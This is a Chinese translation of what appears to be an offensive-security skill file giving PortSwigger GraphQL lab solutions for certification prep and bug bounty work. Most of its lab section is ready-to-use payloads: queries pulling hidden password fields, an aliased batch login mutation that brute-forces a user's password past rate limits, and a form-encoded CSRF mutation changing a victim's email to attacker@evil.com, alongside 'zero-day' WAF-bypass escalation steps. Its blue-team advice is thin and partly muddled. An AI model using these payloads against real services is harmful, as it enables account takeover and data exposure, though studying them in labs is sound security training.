---
name: GraphQL API — Deep Dive
title: GraphQL API —— 深入解析
description: PortSwigger 完整深入解析，针对每一种实验变体提供精确的 Payload，并包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/graphql-labs/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# GraphQL API —— 深入解析

> **深入解析实验手册** —— 覆盖每一种 PortSwigger 实验变体，包含精确的 Payload、
> 绕过技术以及零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金挖掘
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用程序行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试，绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：访问私密文章 🟡 从业者
```graphql
{getBlogPost(id:3){id title postPassword}}
```
查询通过内省发现的隐藏 `postPassword` 字段。
---

### 实验 2：意外的字段暴露 🟡 从业者
内省 → 找到 `User` 类型 → 发现诸如 `password` 的隐藏字段 → 查询它。
---

### 实验 3：寻找隐藏端点 🟡 从业者
尝试：`/graphql`、`/api`、`/api/graphql`、`/graphql/v1`。发送通用查询：`{__typename}`。
---

### 实验 4：绕过暴力破解防护 🟡 从业者
```graphql
mutation {
  login0:login(input:{username:"carlos",password:"123456"}){token}
  login1:login(input:{username:"carlos",password:"password"}){token}
  login2:login(input:{username:"carlos",password:"qwerty"}){token}
}
```
批量别名可绕过按请求计算的速率限制。
---

### 实验 5：GraphQL 上的 CSRF 🟡 从业者
将 Content-Type 改为 `application/x-www-form-urlencoded`：
```
query=mutation{changeEmail(input:{email:"attacker@evil.com"}){email}}
```
表单编码的 GraphQL 绕过了仅检查 JSON 请求的 CSRF 防护。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建能够掩盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞串联以实现升级
5. 尝试编码变体：URL、双重 URL、Unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础的字符串匹配 WAF。 |


## 输出格式
```
漏洞深入解析报告
==============================
目标向量：[端点]
绕过技术：[绕过原理说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署稳健的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/graphql-labs/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
